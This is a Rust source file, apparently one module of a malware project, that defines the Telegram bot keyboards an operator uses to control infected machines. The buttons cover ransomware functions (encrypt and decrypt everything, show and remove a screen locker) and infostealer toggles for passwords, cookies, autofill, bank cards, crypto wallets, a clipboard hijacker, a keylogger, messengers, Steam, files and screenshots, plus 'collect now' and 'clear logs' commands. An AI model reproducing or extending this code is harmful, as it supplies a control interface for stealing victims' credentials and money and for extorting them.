use serde_json::json;

/// Кнопки нижней клавиатуры бота.
/// Callback-данные: команды в формате `cmd:<action>`.
pub fn main_reply_keyboard() -> serde_json::Value {
    json!({
        "keyboard": [
            [
                {"text": "🔒 Зашифровать всё"},
                {"text": "🔓 Расшифровать всё"}
            ],
            [
                {"text": "🖥 Локер"},
                {"text": "❌ Снять локер"}
            ],
            [
                {"text": "📊 Статус"},
                {"text": "📁 Собрать сейчас"}
            ],
            [
                {"text": "⚙ Настройки"},
                {"text": "🔄 Интервал"}
            ],
            [
                {"text": "🧹 Очистить логи"},
                {"text": "⏹ Остановить"}
            ]
        ],
        "resize_keyboard": true,
        "is_persistent": true
    })
}

/// Inline-клавиатура для настроек (toggle каждого модуля)
pub fn settings_inline(cfg: &crate::config::CollectOpts) -> serde_json::Value {
    fn btn(label: &str, key: &str, on: bool) -> serde_json::Value {
        json!({
            "text": format!("{} {}", if on { "🟢" } else { "🔴" }, label),
            "callback_data": format!("toggle:{}", key)
        })
    }
    json!({
        "inline_keyboard": [
            [
                btn("Пароли", "passwords", cfg.passwords),
                btn("Куки",   "cookies",   cfg.cookies)
            ],
            [
                btn("Автозаполнение", "autofill", cfg.autofill),
                btn("История",        "history",  cfg.history)
            ],
            [
                btn("Карты", "cards", cfg.cards),
                btn("Кошельки", "wallets", cfg.wallets)
            ],
            [
                btn("Клипер", "clip", cfg.clip),
                btn("Кейлоггер", "keylog", cfg.keylog)
            ],
            [
                btn("Мессенджеры", "messengers", cfg.messengers),
                btn("Steam", "steam", cfg.steam)
            ],
            [
                btn("Файлы", "files", cfg.files),
                btn("Скриншот", "screenshot", cfg.screenshot)
            ],
            [
                {"text": "⬅ Назад", "callback_data": "menu:main"}
            ]
        ]
    })
}

/// Разбор нажатий текстовой клавиатуры
pub enum KeyboardAction {
    EncryptAll,
    DecryptAll,
    ShowLocker,
    HideLocker,
    Status,
    CollectNow,
    Settings,
    Interval,
    ClearLogs,
    Stop,
    Unknown(String),
}

pub fn parse_text(text: &str) -> KeyboardAction {
    match text {
        "🔒 Зашифровать всё"   => KeyboardAction::EncryptAll,
        "🔓 Расшифровать всё"  => KeyboardAction::DecryptAll,
        "🖥 Локер"              => KeyboardAction::ShowLocker,
        "❌ Снять локер"       => KeyboardAction::HideLocker,
        "📊 Статус"            => KeyboardAction::Status,
        "📁 Собрать сейчас"    => KeyboardAction::CollectNow,
        "⚙ Настройки"          => KeyboardAction::Settings,
        "🔄 Интервал"          => KeyboardAction::Interval,
        "🧹 Очистить логи"     => KeyboardAction::ClearLogs,
        "⏹ Остановить"         => KeyboardAction::Stop,
        other => KeyboardAction::Unknown(other.to_string()),
    }
}
